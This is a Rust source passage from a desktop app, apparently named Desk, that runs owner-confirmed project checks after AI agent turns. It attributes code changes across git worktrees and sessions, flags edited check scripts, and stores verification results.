//! Desk-verified proof for "Gotowe" (Done):
//! Desk itself discovers project checks, asks the owner to confirm them at most once per project
//! (shared across all worktrees and branches), compares script/config edits against the branch's
//! git `base_ref`, enforces the safety brake and "Smooth work" heavy-work limits, serializes Rust
//! compilations across worktrees, deduplicates subsumed checks, executes without secrets or GUI
//! windows, and persists tamper-proof results. Agents have no tool or write path into this module.

pub mod config;
pub mod discover;
pub mod fingerprint;
pub mod runner;
pub mod test_audit;

use config::{
    ConfigStore, ConfirmedCheck, ScriptChange, applicable_checks, detect_script_changes,
    expand_command_clauses, git_toplevel, resolve_run_dir, same_check,
};
use discover::{DiscoveredCheck, discover_checks};
use fingerprint::{CodeState, snapshot};
use runner::{CheckStatus, DEFAULT_TIMEOUT_SECS, NotRunReason, canonical_key, execute};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;
use tauri::{AppHandle, Emitter, Manager, Runtime, State};
use test_audit::{TestAudit, audit_tests};

pub const EVENT: &str = "proof://changed";
const MAX_STORED_RUNS: usize = 200;
const MAX_STORED_TARGETS: usize = 200;
const SLOT_WAIT_POLL: Duration = Duration::from_millis(120);
const WORKTREE_LIST_TIMEOUT: Duration = Duration::from_secs(5);

/// Owner setting in Options → Agents controlling when Desk runs confirmed checks.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum ProofMode {
    /// Default ("Sprawdzaj sam"): runs confirmed checks automatically after turns that changed
    /// files; modified check scripts still run and produce `"passedWithWarning"` (never plain green).
    #[default]
    Auto,
    /// ("Pytaj, gdy zmieni się sprawdzenie"): runs unchanged checks automatically, pauses checks
    /// whose script/config changed in this work until the owner clicks run on the card.
    Ask,
    /// ("Tylko na przycisk"): runs checks only when the owner clicks the button on the card.
    Manual,
}

impl ProofMode {
    pub fn parse(raw: &str) -> Self {
        match raw.trim().to_ascii_lowercase().as_str() {
            "ask" => Self::Ask,
            "manual" => Self::Manual,
            _ => Self::Auto,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Auto => "auto",
            Self::Ask => "ask",
            Self::Manual => "manual",
        }
    }
}

/// One check entry inside a `ProofRun`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofCheckRun {
    pub id: String,
    pub name: String,
    pub command: String,
    pub source: String,
    pub cwd: String,
    pub status: CheckStatus,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub duration_ms: u64,
    pub output: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub not_run_reason: Option<NotRunReason>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub waiting_reason: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub script_change: Option<ScriptChange>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub covered_by: Option<String>,
    pub finished_at_ms: Option<i64>,
}

/// Why a `ProofRun` ended as `"aborted"`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum AbortReason {
    NewMessage,
    User,
    Timeout,
    CodeChanged,
    Shutdown,
}

/// Complete verification run bound to one exact `code_state`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofRun {
    pub run_id: String,
    pub project_root: String,
    pub cwd: String,
    pub code_state: CodeState,
    pub started_at_ms: i64,
    pub finished_at_ms: Option<i64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub abort_reason: Option<AbortReason>,
    pub checks: Vec<ProofCheckRun>,
}

impl ProofRun {
    pub fn is_active(&self) -> bool {
        self.checks
            .iter()
            .any(|c| matches!(c.status, CheckStatus::Running | CheckStatus::Queued))
    }

    pub fn overall(&self, stale: bool) -> &'static str {
        if self.is_active() {
            return "running";
        }
        if stale {
            return "stale";
        }
        if self.checks.is_empty() {
            return "notRun";
        }
        if self.checks.iter().any(|c| c.status == CheckStatus::Failed) {
            return "failed";
        }
        if self.checks.iter().any(|c| c.status == CheckStatus::Aborted) {
            return "aborted";
        }
        if self.checks.iter().all(|c| c.status == CheckStatus::Passed) {
            if self.checks.iter().any(|c| c.script_change.is_some()) {
                return "passedWithWarning";
            }
            return "passed";
        }
        if self
            .checks
            .iter()
            .any(|c| c.not_run_reason == Some(NotRunReason::NoTests))
            && self.checks.iter().all(|c| {
                c.status == CheckStatus::Passed
                    || c.not_run_reason == Some(NotRunReason::NoTests)
            })
        {
            return "noTests";
        }
        "notRun"
    }
}

/// What the Desk window receives for a folder/project.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofView {
    pub project_root: String,
    pub cwd: String,
    /// Branch or folder name when the proof comes from another worktree than the requested folder.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub place_label: Option<String>,
    pub code_state: CodeState,
    pub discovered: Vec<DiscoveredCheck>,
    pub confirmed: Vec<ConfirmedCheck>,
    /// Newly discovered commands not present when checks were confirmed (proposed without blocking).
    pub proposed: Vec<DiscoveredCheck>,
    pub needs_confirmation: bool,
    pub script_changes: BTreeMap<String, ScriptChange>,
    pub run: Option<ProofRun>,
    pub stale: bool,
    /// "passed" | "passedWithWarning" | "failed" | "noTests" | "running" | "aborted" | "stale" | "notRun"
    pub overall: &'static str,
    /// Informational audit of existing tests modified, removed, or disabled in git diff. Never blocks `overall`.
    pub test_audit: TestAudit,
    /// The proof belongs to the last answer of the asked session: its turn changed the code, also with a command, or
    /// ended the checks that its message had stopped. False too when Desk did not see it.
    pub turn_changed: bool,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
struct RunsStore {
    runs: Vec<ProofRun>,
    /// Latest worktree path checked for a session slug (used when a session works in another worktree).
    session_targets: HashMap<String, String>,
    /// Sessions whose last answer changed the code.
    changed_turns: HashSet<String>,
}

/// Live Desk session metadata used for worktree attribution and parent/child relationships.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SessionEntry {
    pub slug: String,
    pub cwd: PathBuf,
    pub parent: Option<String>,
}

/// Abstraction over "Smooth work" heavy test slots + window notification, so unit tests run without Tauri.
pub trait Host: Send + Sync + 'static {
    fn try_take_slot(&self, id: &str, owner: &str) -> Result<(), crate::heavy::Reason>;
    fn release_slot(&self, id: &str);
    fn changed(&self, cwd: &str);
    /// Live Desk sessions for worktree attribution and Manager/sub-session deduplication.
    fn sessions(&self) -> Vec<SessionEntry> {
        Vec::new()
    }
}

struct TauriHost {
    app: AppHandle,
}

impl Host for TauriHost {
    fn try_take_slot(&self, id: &str, owner: &str) -> Result<(), crate::heavy::Reason> {
        if let Some(guard) = self.app.try_state::<crate::thermal::Guard>() {
            guard.try_take_desk_test(id, owner)
        } else {
            Ok(())
        }
    }

    fn release_slot(&self, id: &str) {
        if let Some(guard) = self.app.try_state::<crate::thermal::Guard>() {
            guard.release_desk_test(id);
        }
    }

    fn changed(&self, cwd: &str) {
        let _ = self.app.emit_to("main", EVENT, cwd);
    }

    fn sessions(&self) -> Vec<SessionEntry> {
        let (Some(app_state), Some(chats)) = (
            self.app.try_state::<crate::App>(),
            self.app.try_state::<crate::chat::Chats>(),
        ) else {
            return Vec::new();
        };
        app_state
            .tiles(&chats)
            .into_iter()
            .filter(|t| !t.info.path.is_empty())
            .map(|t| SessionEntry {
                slug: t.info.slug,
                cwd: PathBuf::from(t.info.path),
                parent: t.parent,
            })
            .collect()
    }
}

#[derive(Clone, Debug)]
struct TurnBaseline {
    fingerprint: String,
    head: Option<String>,
}

struct ActiveRun {
    run_id: String,
    cancel: Arc<AtomicBool>,
    abort_reason: Arc<Mutex<Option<AbortReason>>>,
}

#[derive(Clone, Debug)]
struct TurnState {
    cwd_key: String,
    project_root: String,
    cwd_baseline: TurnBaseline,
    /// Baselines of peer worktrees in the same repository at turn start.
    peer_baselines: HashMap<String, TurnBaseline>,
    /// Peer worktree keys explicitly touched by this session's edit/write/worktree tools during the turn.
    touched_worktrees: Vec<String>,
    /// True when an unrelated session had an overlapping active turn in the same `project_root`.
    had_concurrent_unrelated_turn: bool,
    /// True when this turn interrupted an active proof run (or carried over a `NewMessage`-aborted run)
    /// for `cwd`, so Desk resumes checking at turn end even if the turn made no code edits.
    resume_after_turn: bool,
}

struct Inner {
    mode: ProofMode,
    config: ConfigStore,
    runs: Vec<ProofRun>,
    /// Active runs keyed by canonical cwd.
    active: HashMap<String, ActiveRun>,
    /// Active agent turn state, keyed by canonical session slug.
    turns: HashMap<String, TurnState>,
    /// Effective worktree path last verified for a session slug (when work happens outside session cwd).
    session_targets: HashMap<String, String>,
    /// Last observed baseline per `(session_slug, cwd_key)` for stateless terminal turn hooks (e.g. Codex).
    last_seen: HashMap<(String, String), TurnBaseline>,
    /// Sessions whose last finished turn changed the code.
    changed_turns: HashSet<String>,
}

pub struct ProofEngine {
    support_dir: PathBuf,
    config_path: PathBuf,
    runs_path: PathBuf,
    timeout: Duration,
    host: Arc<dyn Host>,
    /// Computer-wide lock preventing concurrent Rust compilations across worktrees inside `proof`.
    rust_lock: Mutex<()>,
    inner: Mutex<Inner>,
}

pub struct AppProof(pub Arc<ProofEngine>);

fn reason_label(reason: crate::heavy::Reason) -> String {
    match reason {
        crate::heavy::Reason::Full { used, limit } => tr!(
            format!("Czeka w kolejce „Płynnej pracy” ({used}/{limit} testów w toku)."),
            format!("Waiting in Smooth work queue ({used}/{limit} tests running).")
        ),
        crate::heavy::Reason::Project => tr!(
            "Czeka w kolejce „Płynnej pracy”: testy tego projektu już trwają.",
            "Waiting in Smooth work queue: tests of this project are already running."
        )
        .into(),
        crate::heavy::Reason::Power => tr!(
            "Wstrzymane: włączono „Potrzebuję mocy”.",
            "Paused: \"I need the power\" is on."
        )
        .into(),
        crate::heavy::Reason::Hot => tr!(
            "Wstrzymane: komputer jest za gorący.",
            "Paused: the computer is too hot."
        )
        .into(),
        crate::heavy::Reason::Memory => tr!(
            "Wstrzymane: mało wolnej pamięci RAM.",
            "Paused: low free memory."
        )
        .into(),
    }
}

impl ProofEngine {
    pub fn new(support_dir: PathBuf, host: Arc<dyn Host>) -> Self {
        Self::with_timeout(support_dir, host, Duration::from_secs(DEFAULT_TIMEOUT_SECS))
    }

    pub fn with_timeout(support_dir: PathBuf, host: Arc<dyn Host>, timeout: Duration) -> Self {
        let config_path = support_dir.join("proof-config.json");
        let runs_path = support_dir.join("proof-runs.json");
        let config = ConfigStore::load(&config_path);
        let stored: RunsStore = std::fs::read(&runs_path)
            .ok()
            .and_then(|b| serde_json::from_slice::<RunsStore>(&b).ok())
            .unwrap_or_default();
        let mut runs = stored.runs;
        let session_targets = stored.session_targets;
        let changed_turns = stored.changed_turns;
        // Any run that was mid-flight when Desk exited is marked aborted so it never hangs forever.
        for run in &mut runs {
            for check in &mut run.checks {
                if matches!(check.status, CheckStatus::Running | CheckStatus::Queued) {
                    check.status = CheckStatus::Aborted;
                    check.waiting_reason = None;
                }
                // Written before Desk told a missing program from a failure.
                if check.status == CheckStatus::Failed && check.exit_code == Some(127) {
                    check.status = CheckStatus::NotRun;
                    check.not_run_reason = Some(NotRunReason::ToolMissing);
                }
            }
            if run.finished_at_ms.is_none() {
                run.finished_at_ms = Some(run.started_at_ms);
            }
        }
        Self {
            support_dir,
            config_path,
            runs_path,
            timeout,
            host,
            rust_lock: Mutex::new(()),
            inner: Mutex::new(Inner {
                mode: ProofMode::Auto,
                config,
                runs,
                active: HashMap::new(),
                turns: HashMap::new(),
                session_targets,
                last_seen: HashMap::new(),
                changed_turns,
            }),
        }
    }

    pub fn set_mode(&self, mode: ProofMode) {
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        g.mode = mode;
    }

    pub fn mode(&self) -> ProofMode {
        self.inner.lock().unwrap_or_else(|e| e.into_inner()).mode
    }

    fn save_store(&self, g: &Inner) {
        let store = RunsStore {
            runs: g.runs.clone(),
            session_targets: g.session_targets.clone(),
            changed_turns: g.changed_turns.clone(),
        };
        if let Ok(bytes) = serde_json::to_vec(&store) {
            let _ = crate::accounts::write_atomic(&self.runs_path, &bytes);
        }
    }

    fn set_session_target(&self, g: &mut Inner, session_slug: &str, target_key: String) {
        let slug = crate::front::canonical_session_slug(session_slug);
        if slug.is_empty() {
            return;
        }
        g.session_targets.insert(slug, target_key);
        if g.session_targets.len() > MAX_STORED_TARGETS {
            g.session_targets.retain(|_, p| Path::new(p).is_dir());
            while g.session_targets.len() > MAX_STORED_TARGETS {
                if let Some(key) = g.session_targets.keys().next().cloned() {
                    g.session_targets.remove(&key);
                } else {
                    break;
                }
            }
        }
    }

    fn project_root_key(cwd: &Path) -> String {
        let base = git_toplevel(cwd).unwrap_or_else(|| cwd.to_path_buf());
        canonical_key(&crate::discovery::project_of(&base))
    }

    /// Read-only view of verification checks, script changes, proposed commands, and latest run for `cwd`.
    pub fn view(&self, cwd: &Path, base_ref: Option<&str>) -> ProofView {
        self.view_for_session(cwd, base_ref, None)
    }

    /// Read-only view for `cwd`, following a session's last verified worktree when its work happened
    /// in another worktree of the same repository.
    pub fn view_for_session(
        &self,
        cwd: &Path,
        base_ref: Option<&str>,
        session: Option<&str>,
    ) -> ProofView {
        let requested_key = canonical_key(cwd);
        let requested_root = Self::project_root_key(cwd);
        let effective_cwd = session
            .map(crate::front::canonical_session_slug)
            .filter(|s| !s.is_empty())
            .and_then(|slug| {
                let target = self
                    .inner
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .session_targets
                    .get(&slug)
                    .cloned()?;
                let p = PathBuf::from(&target);
                (p.is_dir() && Self::project_root_key(&p) == requested_root).then_some(p)
            })
            .unwrap_or_else(|| cwd.to_path_buf());

        let cwd_key = canonical_key(&effective_cwd);
        let project_root = Self::project_root_key(&effective_cwd);
        let code_state = snapshot(&effective_cwd);
        let discovered = discover_checks(&effective_cwd);

        let (all_confirmed, proposed) = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let confirmed = g.config.confirmed_for(&project_root);
            let proposed = g
                .config
                .proposed_for(&project_root, &effective_cwd, base_ref, &discovered);
            (confirmed, proposed)
        };

        let needs_confirmation = all_confirmed.is_empty() && !discovered.is_empty();
        let confirmed = if all_confirmed.is_empty() {
            all_confirmed
        } else {
            applicable_checks(&all_confirmed, &discovered, &effective_cwd, base_ref)
        };

        let latest_run = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            // 1. Exact match in effective cwd for current fingerprint.
            // 2. Exact match in another worktree of the same repo for identical fingerprint (e.g. sub-session ran it).
            // 3. Newest (possibly stale) run in effective cwd.
            g.runs
                .iter()
                .rev()
                .find(|r| r.cwd == cwd_key && r.code_state.fingerprint == code_state.fingerprint)
                .or_else(|| {
                    g.runs.iter().rev().find(|r| {
                        r.project_root == project_root
                            && r.code_state.fingerprint == code_state.fingerprint
                            && reusable_cross_worktree_run(r, &confirmed)
                    })
                })
                .or_else(|| g.runs.iter().rev().find(|r| r.cwd == cwd_key))
                .cloned()
        };

        let mut script_changes = BTreeMap::new();
        for check in &confirmed {
            if let Some(change) = detect_script_changes(check, &effective_cwd, base_ref) {
                script_changes.insert(check.id.clone(), change);
            }
        }
        let stale = latest_run
            .as_ref()
            .is_some_and(|r| !r.is_active() && r.code_state.fingerprint != code_state.fingerprint);
        let overall = match &latest_run {
            Some(run) => {
                let raw = run.overall(stale);
                if raw == "passed" && !script_changes.is_empty() {
                    "passedWithWarning"
                } else {
                    raw
                }
            }
            None => "notRun",
        };
        let test_audit = audit_tests(&effective_cwd, base_ref);
        let turn_changed = session.map(crate::front::canonical_session_slug).is_some_and(|slug| {
            self.inner.lock().unwrap_or_else(|e| e.into_inner()).changed_turns.contains(&slug)
        });
        let place_label = if cwd_key != requested_key {
            place_label_for(&effective_cwd)
        } else if let Some(run) = latest_run.as_ref().filter(|r| r.cwd != requested_key) {
            place_label_for(Path::new(&run.cwd))
        } else {
            None
        };

        ProofView {
            project_root,
            cwd: cwd_key,
            place_label,
            code_state,
            discovered,
            confirmed,
            proposed,
            needs_confirmation,
            script_changes,
            run: latest_run,
            stale,
            overall,
            test_audit,
            turn_changed,
        }
    }

    /// Owner confirms which discovered checks belong to this project (at most once per project,
    /// shared across all worktrees and branches).
    pub fn confirm(&self, cwd: &Path, check_ids: &[String]) -> Result<ProofView, String> {
        let project_root = Self::project_root_key(cwd);
        let discovered = discover_checks(cwd);
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.config.confirm_selection(&project_root, cwd, &discovered, check_ids);
            g.config.save(&self.config_path)?;
        }
        let cwd_key = canonical_key(cwd);
        self.host.changed(&cwd_key);
        Ok(self.view(cwd, None))
    }

    /// Human-triggered verification run from the ProofCard button (`proof_run`).
    /// Runs all confirmed checks for `cwd` (even in `Manual` or `Ask` mode); any check whose
    /// script or config changed in this work still carries `script_change` and results in
    /// `"passedWithWarning"` rather than plain green.
    pub fn run(self: &Arc<Self>, cwd: &Path, base_ref: Option<&str>, force: bool) -> Result<ProofView, String> {
        self.run_with_trigger(cwd, base_ref, force, true, None)
    }

    /// Automatic verification run triggered by Desk after an agent turn that changed files.
    /// Respects `ProofMode`:
    /// - `Manual`: does nothing.
    /// - `Ask`: runs unchanged checks, pauses modified-script checks with `NotRunReason::ScriptChanged`.
    /// - `Auto` (default): runs all confirmed checks, tagging modified-script checks with `script_change`
    ///   so the result is `"passedWithWarning"` (never plain green).
    pub fn run_auto(self: &Arc<Self>, cwd: &Path, base_ref: Option<&str>) -> Result<ProofView, String> {
        self.run_auto_for_session(cwd, base_ref, None)
    }

    fn run_auto_for_session(
        self: &Arc<Self>,
        cwd: &Path,
        base_ref: Option<&str>,
        session_slug: Option<&str>,
    ) -> Result<ProofView, String> {
        if self.mode() == ProofMode::Manual {
            return Ok(self.view_for_session(cwd, base_ref, session_slug));
        }
        self.run_with_trigger(cwd, base_ref, false, false, session_slug)
    }

    /// Records the code state at the start of an agent turn (both `cwd` and peer worktrees of the
    /// same repository) and cancels any stale in-flight proof run in `cwd`.
    pub fn on_turn_start(&self, cwd: &Path, session_slug: &str) {
        let slug = crate::front::canonical_session_slug(session_slug);
        if slug.is_empty() {
            return;
        }
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let project_root = Self::project_root_key(&cwd_canon);
        let cancelled = self.cancel_with_reason(&cwd_canon, AbortReason::NewMessage);
        let state = snapshot(&cwd_canon);
        let cwd_baseline = TurnBaseline {
            fingerprint: state.fingerprint,
            head: state.head,
        };
        let mut peer_baselines = HashMap::new();
        let peers: Vec<(PathBuf, String)> = repo_worktrees(&cwd_canon)
            .into_iter()
            .map(|wt| (canonical_key(&wt), wt))
            .filter(|(key, _)| *key != cwd_key)
            .map(|(key, wt)| (wt, key))
            .collect();
        for (_, wt_key, st) in snapshot_all(peers) {
            peer_baselines.insert(
                wt_key,
                TurnBaseline {
                    fingerprint: st.fingerprint,
                    head: st.head,
                },
            );
        }
        let sessions = self.host.sessions();
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let mut had_concurrent_unrelated_turn = false;
            for (other_slug, other_turn) in &mut g.turns {
                if other_slug != &slug
                    && other_turn.project_root == project_root
                    && !is_related(&sessions, &slug, other_slug)
                {
                    other_turn.had_concurrent_unrelated_turn = true;
                    had_concurrent_unrelated_turn = true;
                }
            }
            let had_pending_new_msg_abort = g
                .runs
                .iter()
                .rev()
                .find(|r| r.cwd == cwd_key && r.code_state.fingerprint == cwd_baseline.fingerprint)
                .is_some_and(|r| {
                    r.overall(false) == "aborted" && r.abort_reason == Some(AbortReason::NewMessage)
                });
            let prev_resume = g
                .turns
                .get(&slug)
                .is_some_and(|t| t.cwd_key == cwd_key && t.resume_after_turn);
            g.last_seen
                .insert((slug.clone(), cwd_key.clone()), cwd_baseline.clone());
            if g.changed_turns.remove(&slug) {
                self.save_store(&g);
            }
            g.turns.insert(
                slug,
                TurnState {
                    cwd_key: cwd_key.clone(),
                    project_root,
                    cwd_baseline,
                    peer_baselines,
                    touched_worktrees: Vec::new(),
                    had_concurrent_unrelated_turn,
                    resume_after_turn: cancelled || had_pending_new_msg_abort || prev_resume,
                },
            );
        }
        if cancelled {
            self.host.changed(&cwd_key);
        }
    }

    /// Records that `session_slug` explicitly wrote/edited a file or created a worktree at `path`
    /// during its active turn. Ignored if outside the turn's repository.
    pub fn on_turn_touch(&self, session_slug: &str, session_cwd: &Path, path: &Path) {
        let slug = crate::front::canonical_session_slug(session_slug);
        if slug.is_empty() || path.as_os_str().is_empty() {
            return;
        }
        let resolved = if path.is_absolute() {
            path.to_path_buf()
        } else {
            session_cwd.join(path)
        };
        let Some(existing_dir) = nearest_existing_dir(&resolved) else {
            return;
        };
        let wt_dir = git_toplevel(&existing_dir).unwrap_or(existing_dir);
        let wt_key = canonical_key(&wt_dir);
        let wt_root = Self::project_root_key(&wt_dir);
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(turn) = g.turns.get_mut(&slug)
            && turn.project_root == wt_root
            && wt_key != turn.cwd_key
        {
            turn.touched_worktrees.retain(|k| k != &wt_key);
            turn.touched_worktrees.push(wt_key);
        }
    }

    /// Scans a shell command run during `session_slug`'s active turn for references to peer
    /// worktrees of the same repository so edits made via shell in another worktree are attributed
    /// cleanly (still gated at turn end by actual fingerprint changes and unrelated-session exclusion).
    pub fn on_turn_command(&self, session_slug: &str, session_cwd: &Path, command: &str) {
        let slug = crate::front::canonical_session_slug(session_slug);
        if slug.is_empty() || command.trim().is_empty() {
            return;
        }
        let cwd_key = canonical_key(session_cwd);
        let peers = repo_worktrees(session_cwd);
        if peers.len() <= 1 {
            return;
        }
        let cmd_norm = command.replace('\\', "/");
        let mut matched: Vec<PathBuf> = Vec::new();
        for wt in peers {
            let wt_key = canonical_key(&wt);
            if wt_key == cwd_key {
                continue;
            }
            let wt_plain = crate::discovery::strip_verbatim_on_windows(wt.clone())
                .to_string_lossy()
                .replace('\\', "/");
            let wt_key_norm = wt_key.replace('\\', "/");
            if (!wt_plain.is_empty() && cmd_norm.contains(&wt_plain))
                || (!wt_key_norm.is_empty() && cmd_norm.contains(&wt_key_norm))
            {
                matched.push(wt);
            }
        }
        for wt in matched {
            self.on_turn_touch(&slug, session_cwd, &wt);
        }
    }

    /// Called from core when an agent turn ends (chat, subsession, or terminal).
    /// Runs confirmed checks automatically ONLY where files actually changed during this turn:
    /// - If `cwd` changed -> checks `cwd`.
    /// - If `cwd` did NOT change -> never runs checks in `cwd`; follows an unambiguously
    ///   attributed changed peer worktree of the same repository (never claiming an unrelated
    ///   session's worktree or guessing during concurrent unrelated turns).
    /// - If no turn baseline was captured -> never infers changes from pre-existing `dirty` state.
    pub fn on_turn_end(
        self: &Arc<Self>,
        cwd: &Path,
        session_slug: &str,
        interrupted: bool,
        errored: bool,
    ) {
        let slug = crate::front::canonical_session_slug(session_slug);
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let turn = {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.turns.remove(&slug)
        };
        if interrupted || errored {
            return;
        }
        let Some(turn) = turn else {
            // Without a start baseline we cannot know whether pre-existing dirty files belong to
            // this turn; never run checks blindly on an untouched dirty folder.
            return;
        };

        let now_cwd = snapshot(&cwd_canon);
        if now_cwd.fingerprint != turn.cwd_baseline.fingerprint {
            self.note_changed_turn(&slug, &cwd_key);
        }
        if self.mode() == ProofMode::Manual {
            return;
        }
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.last_seen.insert(
                (slug.clone(), cwd_key.clone()),
                TurnBaseline {
                    fingerprint: now_cwd.fingerprint.clone(),
                    head: now_cwd.head.clone(),
                },
            );
        }

        if now_cwd.fingerprint != turn.cwd_baseline.fingerprint {
            {
                let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
                self.set_session_target(&mut g, &slug, cwd_key.clone());
                self.save_store(&g);
            }
            let _ = self.run_auto_for_session(&cwd_canon, turn.cwd_baseline.head.as_deref(), Some(&slug));
            return;
        }

        // `cwd` did NOT change during this turn — never run checks in `cwd`.
        // Look for an unambiguously attributed changed peer worktree in the same repository.
        let sessions = self.host.sessions();
        let mut child_cwds: HashSet<String> = HashSet::new();
        let mut unrelated_cwds: HashSet<String> = HashSet::new();
        for s in &sessions {
            let s_slug = crate::front::canonical_session_slug(&s.slug);
            let s_key = canonical_key(&s.cwd);
            if s_key == cwd_key {
                continue;
            }
            if is_descendant(&sessions, &s_slug, &slug) {
                child_cwds.insert(s_key);
            } else if !is_related(&sessions, &s_slug, &slug) {
                unrelated_cwds.insert(s_key);
            }
        }
        // Also exclude peer worktrees where another unrelated session currently has an active turn.
        {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            for (other_slug, other_turn) in &g.turns {
                if other_slug != &slug
                    && other_turn.cwd_key != cwd_key
                    && !is_related(&sessions, other_slug, &slug)
                {
                    unrelated_cwds.insert(other_turn.cwd_key.clone());
                }
            }
        }

        let mut touched_candidates: Vec<(usize, PathBuf, String, Option<String>)> = Vec::new();
        let mut child_candidates: Vec<(PathBuf, String, Option<String>)> = Vec::new();
        let mut unowned_candidates: Vec<(PathBuf, String, Option<String>)> = Vec::new();
        // A worktree made for a session, or the work of that session, is no change of this answer.
        let mut changed_here = false;

        let peers: Vec<(PathBuf, String)> = repo_worktrees(&cwd_canon)
            .into_iter()
            .map(|wt| (canonical_key(&wt), wt))
            .filter(|(key, _)| *key != cwd_key && !unrelated_cwds.contains(key))
            .map(|(key, wt)| (wt, key))
            .collect();
        for (wt, wt_key, now_wt) in snapshot_all(peers) {
            let (changed, base_head) = match turn.peer_baselines.get(&wt_key) {
                Some(b) => (now_wt.fingerprint != b.fingerprint, b.head.clone()),
                None => (
                    now_wt.dirty
                        || now_wt.head != turn.cwd_baseline.head
                        || turn.touched_worktrees.iter().any(|k| k == &wt_key)
                        || child_cwds.contains(&wt_key),
                    turn.cwd_baseline.head.clone(),
                ),
            };
            if !changed {
                continue;
            }
            let known = turn.peer_baselines.contains_key(&wt_key);
            let changed_code = |state: &CodeState| {
                known || state.dirty || (state.head != turn.cwd_baseline.head && config::has_own_commit(&wt))
            };
            let touched = turn.touched_worktrees.contains(&wt_key);
            changed_here |= !child_cwds.contains(&wt_key)
                && (touched || !turn.had_concurrent_unrelated_turn)
                && changed_code(&now_wt);
            if let Some(pos) = turn.touched_worktrees.iter().rposition(|k| k == &wt_key) {
                touched_candidates.push((pos, wt, wt_key, base_head));
            } else if child_cwds.contains(&wt_key) {
                child_candidates.push((wt, wt_key, base_head));
            } else if !turn.had_concurrent_unrelated_turn {
                unowned_candidates.push((wt, wt_key, base_head));
            }
        }

        if changed_here {
            self.note_changed_turn(&slug, &cwd_key);
        }
        let chosen: Option<(PathBuf, String, Option<String>)> = if let Some((_, wt, key, base)) =
            touched_candidates.into_iter().max_by_key(|(pos, _, _, _)| *pos)
        {
            Some((wt, key, base))
        } else if child_candidates.len() == 1 {
            child_candidates.into_iter().next()
        } else if !child_candidates.is_empty() {
            // Multiple child worktrees changed during this Manager turn: prefer one with an
            // existing run (especially failed) or the most recently started run.
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            child_candidates
                .into_iter()
                .max_by_key(|(_, key, _)| {
                    g.runs
                        .iter()
                        .rev()
                        .find(|r| r.cwd == *key)
                        .map_or((0u8, 0i64), |r| {
                            let sev = u8::from(r.overall(false) == "failed");
                            (sev, r.started_at_ms)
                        })
                })
        } else if unowned_candidates.len() == 1 {
            unowned_candidates.into_iter().next()
        } else {
            None
        };

        if let Some((target_wt, target_key, base_head)) = chosen {
            {
                let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
                self.set_session_target(&mut g, &slug, target_key);
                self.save_store(&g);
            }
            let _ = self.run_auto_for_session(&target_wt, base_head.as_deref(), Some(&slug));
            self.host.changed(&cwd_key);
        } else if turn.resume_after_turn {
            // A previous proof run in `cwd` was interrupted by this turn's new message; finish
            // checking `cwd` now even though the follow-up turn did not edit files. Already-passed
            // checks for this exact fingerprint are reused inside `run_with_trigger`. Their proof is under this answer.
            self.note_changed_turn(&slug, &cwd_key);
            let _ = self.run_auto_for_session(&cwd_canon, turn.cwd_baseline.head.as_deref(), Some(&slug));
        }
    }

    /// The card under the answer is already there when the turn ends, so it is told to look again.
    fn note_changed_turn(&self, slug: &str, cwd_key: &str) {
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            if g.changed_turns.insert(slug.to_string()) {
                self.save_store(&g);
            }
        }
        self.host.changed(cwd_key);
    }

    /// Turn-end handler for terminal agents without a turn-start hook (e.g. Codex `.turn` marker).
    /// Compares against the previous observed fingerprint for this session; on first observation
    /// records the baseline without running checks on pre-existing dirty files.
    pub fn on_stateless_turn_end(self: &Arc<Self>, cwd: &Path, session_slug: &str) {
        let slug = crate::front::canonical_session_slug(session_slug);
        if slug.is_empty() || self.mode() == ProofMode::Manual {
            return;
        }
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let now = snapshot(&cwd_canon);
        let prev = {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.last_seen.insert(
                (slug.clone(), cwd_key.clone()),
                TurnBaseline {
                    fingerprint: now.fingerprint.clone(),
